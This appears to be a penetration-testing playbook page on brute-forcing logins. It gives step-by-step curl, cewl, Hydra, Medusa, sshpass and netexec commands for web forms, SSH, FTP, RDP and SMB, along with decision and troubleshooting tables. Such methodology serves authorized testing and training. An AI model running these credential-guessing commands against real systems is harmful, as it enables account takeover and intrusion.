> **Purpose:** brute forcing is the last resort after enumeration, not the first move. A valid username from the web app, a password policy you understand, and the right failure signature turn an impossible guessing problem into a few thousand requests. This page covers finding the login surface, testing defaults and username-as-password, building a small targeted list, driving Hydra and Medusa, and stopping before you lock the account.

## Detect the login surface

### Step 01 — Baseline the login and read its failure

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
curl -sS -i "http://<TARGET_IP>/login" | head -30
curl -sS -i -d "username=admin&password=wrongpass" "http://<TARGET_IP>/login" | grep -Ei "invalid|incorrect|failed|HTTP/|location"
curl -sS -i -d "username=admin&password=wrongpass" "http://<TARGET_IP>/login" -o /dev/null -w "%{http_code}\n"
```

**Look for:** the form field names, the failure string, and whether a bad login returns `200` with an error or a `302` back to the form. Both are usable, but the rule must match.
**Decision:** the failure is a string → use `F=` in Hydra. Failure is a redirect → use `S=` or compare the absence of a session cookie.
**Next:** Step 02.
**Common mistake:** matching `S=200`. Almost every response is 200, including failures, so Hydra reports every attempt as a hit.
**Evidence:** the form HTML, the failure string or status, and the field names (`username`, `pass`, `user`, `pwd` vary).

### Step 02 — Try defaults and username-as-password first

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
# never a waste: empty password and password == username
medusa -h <TARGET_IP> -U users.txt -e ns -M ssh -v 4
hydra -l admin -p admin <TARGET_IP> ssh -t 4
curl -sS -i -d "username=admin&password=admin" "http://<TARGET_IP>/login" | grep -Ei "invalid|incorrect|dashboard|logout"
```

**Look for:** `(empty)` or `user:user` succeeding, or a dashboard/logout link after the default pair.
**Decision:** a default works → log in and enumerate the app. Nothing → build a list from what the app already told you (Step 03).
**Next:** Step 03.
**Common mistake:** skipping this and launching rockyou. Defaults and username-as-password are common enough to test in seconds.
**Evidence:** the credential pair, the service, and the response that proves the login.

### Step 03 — Build a small, targeted credential list

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
# usernames harvested from the app, not guessed
curl -sS "http://<TARGET_IP>/wp-json/wp/v2/users" | jq -r '.[].slug' > users.txt
# words that appear on the site itself
cewl -d 2 -m 5 -w site-words.txt "http://<TARGET_IP>/"
# short policy guesses around a discovered name
printf '%s\n' 'Summer2026!' 'Winter2026!' 'Company123!' > policy-guesses.txt
wc -l users.txt site-words.txt policy-guesses.txt
```

**Look for:** a handful of plausible usernames and a password list small enough to finish inside the engagement window.
**Decision:** the policy is known (length, rotation, complexity) → generate around it. Unknown → try a short common list before rockyou.
**Next:** Step 04.
**Common mistake:** brute forcing a user list you invented. A username found in an API, author archive, or email is worth more than a thousand guesses.
**Evidence:** where each username came from, the password policy, and the final list sizes.

## Attack the login

### Step 04 — Hydra against a web form

**Priority:** Advanced · **Run on:** Kali · **Status:** Documented

**Prerequisites:** the login form fields, the failure string, and a short credential list. Brute forcing is noisy and can lock accounts; confirm the policy in Step 01.

```bash
hydra -l admin -P passwords.txt <TARGET_IP> http-post-form \
  "/login:username=^USER^&password=^PASS^:F=Invalid credentials" -t 4 -f -V
hydra -L users.txt -P passwords.txt <TARGET_IP> http-post-form \
  "/login:username=^USER^&password=^PASS^:S=302" -t 4 -f
hydra -l admin -P passwords.txt <TARGET_IP> http-post-form \
  "/login:username=^USER^&password=^PASS^:F=Invalid:H=Cookie\: session=abc123" -t 4 -f
```

**Look for:** `[200][http-post-form] host: ... login: ... password: ...`, then a login you can reproduce by hand.
**Decision:** a hit → log in and move on. Constant false positives → the failure rule is wrong; re-check Step 01. Lockout messages → stop and slow down.
**Next:** authenticated enumeration, or Step 06 to verify.
**Common mistake:** leaving `-t 16` on a small app. Four threads is enough; high concurrency causes lockouts and dropped connections.
**Evidence:** the full Hydra command, the hit, and a manual login with the same pair.

### Step 05 — Basic auth and network services

**Priority:** Advanced · **Run on:** Kali · **Status:** Documented

```bash
hydra -L users.txt -P passwords.txt <TARGET_IP> http-get -f -t 4
hydra -L users.txt -P passwords.txt <TARGET_IP> ssh -t 4 -f
hydra -L users.txt -P passwords.txt -s 2121 <TARGET_IP> ftp -t 4 -f
hydra -l administrator -P passwords.txt <TARGET_IP> rdp -t 2 -f
medusa -h <TARGET_IP> -U users.txt -P passwords.txt -M smb -t 2 -f
```

**Look for:** service-specific success lines, then a real login with `ssh`, `ftp`, `xfreerdp` or `netexec`.
**Decision:** SSH works → use the shell. SMB works → check shares and local admin rights. RDP works → move to the Windows workflow.
**Next:** the matching service page (SSH, SMB, RDP, WinRM).
**Common mistake:** running high thread counts against SSH or RDP. OpenSSH `MaxStartups` and NLA timeouts will drop attempts and produce false negatives.
**Evidence:** the service, the credential, and the successful protocol login.

### Step 06 — Verify, then stop

**Priority:** Advanced · **Run on:** Kali · **Status:** Documented

```bash
curl -sS -c cookies.txt -d "username=<USERNAME>&password=<PASSWORD>" "http://<TARGET_IP>/login" -L | grep -Ei "logout|dashboard"
sshpass -p '<PASSWORD>' ssh <USERNAME>@<TARGET_IP> 'id'
netexec smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --shares
```

**Look for:** a session cookie and authenticated content, `uid=` over SSH, or readable shares over SMB.
**Decision:** the credential reproduces by hand → record it and stop the brute force. It does not → it was a false positive; fix the rule before continuing.
**Next:** authenticated enumeration on the target service.
**Common mistake:** treating one tool's hit as truth. Replaying it by hand is the only confirmation that matters.
**Evidence:** the manual login, the account's privileges, and the command that proved it.

## Decision tree

| Finding | Do this | Do not |
| --- | --- | --- |
| Failure string known | Hydra `F=` rule (Step 04) | Use `S=200` |
| Failure is a redirect | `S=302` or cookie check | Assume every redirect is success |
| Usernames found in the app | Small targeted list (Step 03) | Guess a user list |
| Default or `user:user` works | Stop and log in (Step 02) | Keep brute forcing |
| Lockout message appears | Stop, slow down, use discovered creds | Raise the thread count |
| Hit from Hydra | Replay by hand (Step 06) | Report it unverified |

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| Every attempt is a hit | Failure rule matches failures | Use `F=` with the exact string |
| No hits but creds are valid | Field names or encoding wrong | Capture the real request in a proxy |
| `302` on every try | App redirects failures too | Match the `Location` or a cookie |
| SSH attempts drop | `MaxStartups` | `-t 4` or lower |
| RDP is slow or times out | NLA / CredSSP | `-t 2`, longer timeout |
| Account locked | Too many attempts | Stop, wait, use another account |

## Evidence

- The login URL, field names, and exact failure signature.
- Where usernames came from and the password policy.
- The brute-force command, thread count, and list sizes.
- The hit and the manual login that reproduced it.
- The account's privileges and any lockout observed.

## References

- `hydra -h`, `man hydra`, `medusa -h`.
- Hydra: <https://github.com/vanhauser-thc/thc-hydra>
- Medusa: <https://github.com/jmk-foofus/medusa>
- OWASP authentication cheat sheet: <https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html>

## Verification note

Commands were adapted from the private lotus-vault field notes and checked against the locally installed `hydra`. `medusa` is not installed here, so its steps name the package and the equivalent Hydra form. No target was contacted, so every step is **Documented**. Success rules, lockout behaviour and thread limits are environment dependent; Steps 04–06 are **Advanced** and generate authentication traffic.
